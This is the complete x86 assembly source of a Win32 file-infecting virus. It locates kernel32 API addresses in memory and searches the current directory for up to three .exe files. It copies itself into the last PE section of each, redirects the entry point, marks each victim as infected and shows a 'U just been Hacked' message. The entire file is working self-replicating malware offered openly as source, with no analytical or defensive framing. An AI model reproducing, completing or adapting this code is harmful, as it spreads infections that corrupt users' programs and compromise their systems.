.386p
.model flat, stdcall
option casemap: none

.data

.code

VirusStart:
	call Delta
Delta:
	pop ebp
	sub ebp, offset Delta
	mov eax, total_size	
	mov esi, [esp]
	and esi, 0FFFF0000h
	call GetK32
	mov dword ptr [ebp+offset kernel32_offset], eax
	lea edi, [ebp+offset @@Offsetz]
	lea esi, [ebp+offset @@Namez]
	call GetApis
	call MessageBoxApi
	call DirScan
	call MessageBoxPopUp

;-----------------------------------------------------------------
;MessageBox
;-----------------------------------------------------------------
MessageBoxPopUp PROC
	push ebp
	push 0
	mov eax, offset NewTitle
	add eax, ebp
	push eax
	mov eax, offset NewMessage
	add eax, ebp
	push eax
	push 0
	mov eax, dword ptr [ebp+offset MessageBoxA_offset]
	call eax
	pop ebp
;-------------------------------------------------------------------------
	mov ecx, dword ptr [ebp+offset FirstEntry]
	add ebp, offset Delta
	sub ebp, ecx
	sub ebp, 5
	mov eax, ebp
	jmp eax

MessageBoxPopUp endp
	

DirScan:
	lea eax, [ebp+offset CurrentDir]		;retrieve the path of Current
	push eax					;directory
	push 128h					;buffer size > 260
	mov eax, [ebp+offset GetCurrentDirectoryA_offset]
	call eax
	
	lea eax, [ebp+offset CurrentDir]
	push eax
	mov eax, [ebp+offset SetCurrentDirectoryA_offset]
	call eax
	
	mov dword ptr [ebp+offset Counter], 3
	call SearchFiles
	
	ret

SearchFiles:
	push ebp	;save ebp
	lea eax, dword ptr [ebp+offset Win32FindData]	;load the Win32_Find_Data structure
	push eax
	lea eax, [ebp+offset exe_mask]				;search *.exe
	push eax
	call [ebp+offset FindFirstFileA_offset]
	pop ebp
	
	inc eax						;check with eax=FFFFFFFF+1
	jz SearchClose					;fail
	dec eax						;get the original FileHandle
	mov dword ptr [ebp+offset SearchHandle], eax	;save FileHandle
	mov esi, offset Win32FindData.FileName		;esi=pointer to FileName
	add esi, ebp
	mov dword ptr [ebp+offset FilePointer], esi		;save the Pointer to FileName
	
	cmp [Win32FindData.FileSizeHigh+ebp], 0		;high 32 bits of FileSize
	jne SearchNext					;way too big for us 
	
	mov ecx, [Win32FindData.FileSizeLow+ebp]		;ecx=File Size
	mov dword ptr [ebp+offset NewFileSize], ecx		;NewFileSize will change in InfectFiles 
	mov dword ptr [ebp+offset OriginFileSize], ecx 	;routine
	call InfectFiles			
	
	dec dword ptr [ebp+offset Counter]			;Counter - 1
	cmp dword ptr [ebp+offset Counter], 0
	je SearchHandleClose
	
SearchNext:
	push ebp
	lea eax, dword ptr [ebp+offset Win32FindData]
	push eax
	mov eax, dword ptr [ebp+offset SearchHandle]	;eax=Search Handle
	push eax
	call [ebp+offset FindNextFileA_offset]
	pop ebp
	
	cmp eax, 0						;error?
	je SearchHandleClose				;done
	
	mov esi, offset Win32FindData.FileName
	add esi, ebp
	mov dword ptr [ebp+offset FilePointer], esi		;esi=File Pointer
	
	cmp [Win32FindData.FileSizeHigh+ebp], 0
	jne SearchNext
	
	mov ecx, [Win32FindData.FileSizeLow+ebp]		;ecx=File Size
	mov dword ptr [ebp+offset NewFileSize], ecx	 	;save it
	mov dword ptr [ebp+offset OriginFileSize], ecx
	call InfectFiles
	
	dec dword ptr [ebp+offset Counter]			;Counter - 1
	cmp dword ptr [ebp+offset Counter], 0
	jne SearchNext

SearchHandleClose:
	push dword ptr [ebp+offset SearchHandle]
	mov eax, [ebp+offset FindClose_offset]
	call eax	
	cmp eax, 0
	je SearchClose

SearchClose:
	ret

InfectFiles:	
	pushad   ;save all the register before start infect
	
	mov dword ptr [ebp+offset InfectedFlag], 0														
	mov ecx, dword ptr [ebp+offset NewFileSize]
	cmp ecx, MinimumFileSize				;minimum FileSize=400h
	jb JumpOut
	
	add ecx, total_size
	mov dword ptr [ebp+offset NewFileSize], ecx
	
	push ebp
	push dword ptr [ebp+offset FilePointer]
	mov eax, [ebp+offset GetFileAttributesA_offset]
	call eax
	pop ebp
	mov dword ptr [ebp+offset FileAttribute], eax	;save the original file attribute
	
	push ebp
	push 00000080h					;set file attribute = any
	push dword ptr [ebp+offset FilePointer]
	mov eax, [ebp+offset SetFileAttributesA_offset]
	call eax
	pop ebp
	
	cmp eax, 0						;error?
	jz ErrorOpenExe
	
	push ebp
	push 0h
	push 00000080h
	push 00000003h
	push 0h
	push 00000001h
	push 80000000h or 40000000h
	push dword ptr [ebp+offset FilePointer]
	mov eax, [ebp+offset CreateFileA_offset]
	call eax
	pop ebp
	
	inc eax						;if error, eax=0FFFFFFFFh. eax = eax+1
	cmp eax, 0						;error?
	jz ErrorOpenExe
	dec eax
	mov dword ptr [ebp+offset FileHandle], eax		;save the FileHandle
	
	push ebp
	push dword ptr [ebp+offset NewFileSize]
	push 0h
	mov eax, [ebp+offset GlobalAlloc_offset]
	call eax
	pop ebp
	
	cmp eax, 0h
	jz ErrorBuffer					;error?
	mov dword ptr [ebp+offset MemoryHandle], eax	;save
	
	push ebp
	lea eax, [ebp+offset ByteRead]
	push 0h
	push eax
	push dword ptr [ebp+offset OriginFileSize]
	push dword ptr [ebp+offset MemoryHandle]
	push dword ptr [ebp+offset FileHandle]
	mov eax, [ebp+offset ReadFile_offset]
	call eax
	pop ebp
	
	cmp eax, 0h						;error?
	jz ErrorReadExe
	
	push ebp
	push 0h
	push 0h
	push 0h
	push dword ptr [ebp+offset FileHandle]
	mov eax, [ebp+offset SetFilePointer_offset]
	call eax
	pop ebp
	
	inc eax						;if fail, eax=0FFFFFFFFh. eax = eax+1
	cmp eax, 0h
	jz ErrorReadExe
	
	mov esi, dword ptr [ebp+offset MemoryHandle]
	cmp word ptr [esi], "ZM"
	jnz ErrorReadExe
	
	xor eax, eax					;eax = 0
	mov eax, dword ptr [esi+3ch]			;eax = offset PE Header
	add esi, eax					;esi = point to PE Header
	cmp dword ptr [esi], "EP"				;PE file ?
	jz StartInfect
	mov dword ptr [ebp+offset InfectedFlag], 0FFh
	jmp ErrorReadExe
	
StartInfect:
	mov dword ptr [ebp+offset PEHeader], esi
	cmp dword ptr [esi+4ch], "31"			;infected?
	jz InfectError
	mov dword ptr [esi+4ch], "31"			;put the infected symbol
	
	mov ebx, [esi+74h]					;ebx=NumberOfRvaAndSizes
	shl ebx, 3						;ebx=ebx*8
	xor eax, eax					;eax=0
	mov ax, word ptr [esi+06h]				;ax = Number of Sections
	dec eax						;eax=eax-1
	mov ecx, 28h
	mul ecx						;eax=eax*ecx
	add eax, ebx
	add esi, 78h
	add esi, eax					;now esi point to Last Section
	
	mov edi, dword ptr [ebp+offset PEHeader]		;edi=PE Header
	mov eax, [esi+0ch]					;eax= VirtualAddress
	add eax, dword ptr [esi+10h]			;eax = VirtualAddress+SizeOfRawData
	xchg eax, [edi+28h]					;eax = Original AddressOfEntryPoint
	;add eax, [edi+34h]					;eax= Original AddressOfEntryPoint+ImageBase
	
	mov ecx, [edi+28h]
	sub ecx, eax
	mov dword ptr [ebp+offset FirstEntry], ecx
	
	mov ecx, total_size
	add [esi+08h], ecx					;New VirtualSize= Original VirtualSize+VirusSize
	mov eax, [esi+08h]					;eax = New VirtualSize
	add eax, [esi+0ch]					;eax = New VirtualSize+VirtualAddress
	mov ebx, [edi+38h]             ; ebx = SectionAlignment (found at offset 0x38 in PE header)
	dec ebx                        ; ebx = SectionAlignment - 1
	add eax, ebx                   ; add ebx to ensure alignment
	not ebx
	and eax, ebx               ; clear the lower bits to align to SectionAlignment

	mov [edi+50h], eax             ; eax = aligned SizeOfImage
	
	mov eax, [esi+10h]					;eax=SizeOfRawData
	add [esi+10h], ecx					;New SizeOfRawData= Old SizeOfRawData+VirusSize
	or dword ptr [esi+24h], 0A0000020h
	mov edi, [esi+14h]
	mov ebx, dword ptr [ebp+offset MemoryHandle]
	add edi, ebx
	add edi, eax

	;mov esi, dword ptr [ebp+offset FirstEntry]
	;add esi, edi
	;mov dword ptr [ebp+offset ORIGINAL], esi

	mov esi, offset VirusStart
	add esi, ebp

	rep movsb

	lea eax, [ebp+offset ByteRead]
	push ebp
	push 0h
	push eax
	push dword ptr [ebp+offset NewFileSize]
	push dword ptr [ebp+offset MemoryHandle]
	push dword ptr [ebp+offset FileHandle]
	mov eax, [ebp+offset WriteFile_offset]
	call eax
	pop ebp
	
InfectError:
ErrorReadExe:
	push ebp
	push dword ptr [ebp+offset MemoryHandle]
	mov eax, [ebp+offset GlobalFree_offset]
	call eax
	pop ebp

ErrorBuffer:
	push ebp
	push dword ptr [ebp+offset FileHandle]
	;call aCloseHandle
	mov eax, [ebp+offset CloseHandle_offset]
	call eax
	pop ebp

ErrorOpenExe:
	push ebp
	push dword ptr [ebp+offset FileAttribute]
	push dword ptr [ebp+offset FilePointer]
	call [ebp+offset SetFileAttributesA_offset]
	;mov eax, [ebp+offset SetFileAttributesA_offset]
	;call eax
	pop ebp
	jmp InfectCheck

InfectFail:
	stc
	jmp JumpOut
InfectCheck:
	cmp dword ptr [ebp+offset InfectedFlag], 0FFh
	jz InfectFail
	clc

JumpOut:
	popad
	ret

;-----------------------------------------------------------------
; Get kernel32_address
;-----------------------------------------------------------------
GetK32 PROC
CheckK32:
	cmp word ptr [esi], "ZM"		
	je WegotK32
	sub esi, 10000h
	jmp CheckK32

WegotK32:
	mov eax, esi
	ret

GetK32 endp

GetApis	PROC
@@1:
	mov eax, dword ptr [ebp+kernel32_offset]
	push esi
	push edi
	call GetApi
	pop edi
	pop esi

	mov [edi], eax					;store API address in eax ----> edi
	add edi, 4							
	
@@2:
	inc esi
	cmp byte ptr [esi], 0
	jne @@2
	inc esi
	cmp byte ptr [esi], 0FFh				;ended?
	jnz @@1							
	ret										
GetApis endp

GetApi	PROC
	mov ebx, [eax+3ch]					;ebx=offset PE header
	add ebx, eax					;ebx=point to PE header
	mov ebx, [ebx+78h]					;ebx=point to ExportDirectory Virtual Address
	add ebx, eax					;normalize, ebx=point to ExportDirectory
	
	xor edx, edx					;edx=0
	mov ecx, [ebx+20h]					;ecx=point to AddressOfNames
	add ecx, eax					;normalize
	push esi						;save to stack
	push edx						;save to stack

NextApi:
	pop edx
	pop esi
	inc edx						;edx=the index into AddressOfOrdinals+1
	mov edi, [ecx]					;edi=API function export by Kernel32.dll
	add edi, eax					;normalize
	add ecx, 4						;point to next API function
	push esi						;save to stack
	push edx

CompareApi:
	mov dl, [edi]					;dl=API function export by Kernel32.dll
	mov dh, [esi]					;dh=API function we looking for
	cmp dl, dh						;match?
	jne NextApi						;not match....ok...next API 
	inc edi						;if match, compare next byte
	inc esi								
	cmp byte ptr [esi], 0				;finish?
	je GetAddr						;jmp to get the address of API function
	jmp CompareApi						

GetAddr:
	pop edx
	pop esi
	dec edx						;edx-1 (because edx=index point to zero -finish)
	shl edx, 1						;edx=edx*2
	
	mov ecx, [ebx+24h]
	add ecx, eax
	add ecx, edx					;ecx=ordinals
	
	xor edx,edx
	mov dx, [ecx]
	shl edx, 2						;edx=edx*4
	mov ecx, [ebx+1ch]					;ecx=RVA AddressOfFunctions
	add ecx, eax					;normalize
	add ecx, edx						
	add eax, [ecx]					;eax=address of API function we looking for 
	ret
	
GetApi	endp

;-----------------------------------------------------------------------------
;call API MessageBoxA
;-----------------------------------------------------------------------------
MessageBoxApi	proc
	mov eax, offset User32Dll
	add eax, ebp
	push eax
	mov eax, dword ptr [ebp+offset LoadLibraryA_offset]
	call eax
	
	mov esi, offset MessageBoxA_name
	add esi, ebp
	push esi
	;mov esi, offset MessageBoxA_name
	;push esi
	push eax
	mov eax, dword ptr [ebp+offset GetProcAddress_offset]
	call eax
	
	
	mov		dword ptr [ebp+offset MessageBoxA_offset], eax
	ret

MessageBoxApi endp	


;-----------------------------------------------------------------
; API function to call
;----------------------------------------------------------------- 
	MessageBoxA_name			db "MessageBoxA", 0
	MessageBoxA_offset			dd 00000000h
	
	db 0
	@@Namez:
	GetProcAddress_name 		db "GetProcAddress", 0
	LoadLibraryA_name 			db "LoadLibraryA", 0
	ExitProcess_name			db "ExitProcess", 0
	FindFirstFileA_name 		db "FindFirstFileA", 0
	FindNextFileA_name 			db "FindNextFileA", 0
	FindClose_name 				db "FindClose", 0
	CreateFileA_name			db "CreateFileA", 0
	ReadFile_name 				db "ReadFile", 0
	WriteFile_name 				db "WriteFile", 0
	SetFilePointer_name 		db "SetFilePointer", 0
	CloseHandle_name 			db "CloseHandle", 0                     
    CreateFileMapping_name    	db "CreateFileMapping", 0
    GetCurrentDirectoryA_name   db "GetCurrentDirectoryA", 0
    GetFileAttributesA_name     db "GetFileAttributesA", 0
    GetFileSize_name            db "GetFileSize", 0
    GetFileTime_name            db "GetFileTime", 0	
    GlobalAlloc_name          	db "GlobalAlloc", 0
	GlobalFree_name				db "GlobalFree", 0
	SetCurrentDirectoryA_name	db "SetCurrentDirectoryA", 0
    SetEndOfFile_name           db "SetEndOfFile", 0
    SetFileAttributesA_name     db "SetFileAttributesA", 0	
    SetFileTime_name        	db "SetFileTime", 0	
	db 0FFh
    
	@@Offsetz:
	GetProcAddress_offset 		dd 00000000h
	LoadLibraryA_offset 		dd 00000000h
	ExitProcess_offset			dd 00000000h
	FindFirstFileA_offset 		dd 00000000h
	FindNextFileA_offset 		dd 00000000h
	FindClose_offset 			dd 00000000h
	CreateFileA_offset			dd 00000000h
	ReadFile_offset 			dd 00000000h
	WriteFile_offset			dd 00000000h
	SetFilePointer_offset 		dd 00000000h
	CloseHandle_offset 			dd 00000000h             
    CreateFileMapping_offset    dd 00000000h
    GetCurrentDirectoryA_offset dd 00000000h
    GetFileAttributesA_offset   dd 00000000h
    GetFileSize_offset          dd 00000000h
    GetFileTime_offset          dd 00000000h	
    GlobalAlloc_offset   		dd 00000000h
	GlobalFree_offset			dd 00000000h
	SetCurrentDirectoryA_offset	dd 00000000h
    SetEndOfFile_offset         dd 00000000h
    SetFileAttributesA_offset   dd 00000000h	
    SetFileTime_offset        	dd 00000000h	

;-----------------------------------------------------------------
; Paramter
;----------------------------------------------------------------- 
	kernel32_offset 	dd 00000000h
	Counter 			dd 00000000h
	SearchHandle		dd 00000000h
	FileHandle			dd 00000000h
	FilePointer			dd 00000000h
	OriginalFileTime	dd 00000000h
	FileAttribute		dd 00000000h
	MemoryHandle		dd 00000000h
	NewFileSize			dd 00000000h
	PEHeader			dd 00000000h
	InfectedFlag		dd 00000000h
	OriginFileSize		dd 00000000h
	FirstEntry			dd 00000000h
	ORIGINAL			dd 00000000h
	ByteRead			dd ?

	User32Dll			db	"User32.dll", 0		;User32.dll
	CurrentDir          db    128h dup (0)
	exe_mask 			db "*.exe", 0	;target file *.exe
	total_size			equ	(offset VirusEnd - offset VirusStart)


	NewTitle		db	"New announcement", 0
	NewMessage		db	"U just been Hacked", 0


	max_path			equ	260
	MinimumFileSize		equ	1024d

	filetime		STRUC						;file time structure
			FT_dwLowDateTime	DD ?	
			FT_dwHighDateTime	DD ?
	filetime		ENDS	


win32_find_data                 STRUC             
         FileAttributes          DD ?              			; attributes
         CreationTime            filetime <>        			; time of creation
         LastAccessTime          filetime <>        			; last access time
         LastWriteTime           filetime <>        			; last modificationm
         FileSizeHigh            DD ?              			; filesize
         FileSizeLow             DD ?              			; -"-
         Reserved0               DD ?              			;
         Reserved1               DD ?              			;
         FileName                DB max_path DUP (?) 			; long filename
         AlternateFileName       DB 13 DUP (?)     			; short filename
                                 DB 3 DUP (?)      			; dword padding
 win32_find_data                 ENDS              			;
                                                   			;
 Win32FindData    win32_find_data <>                			; our search area
	
VirusEnd:

end	VirusStart

	
	
	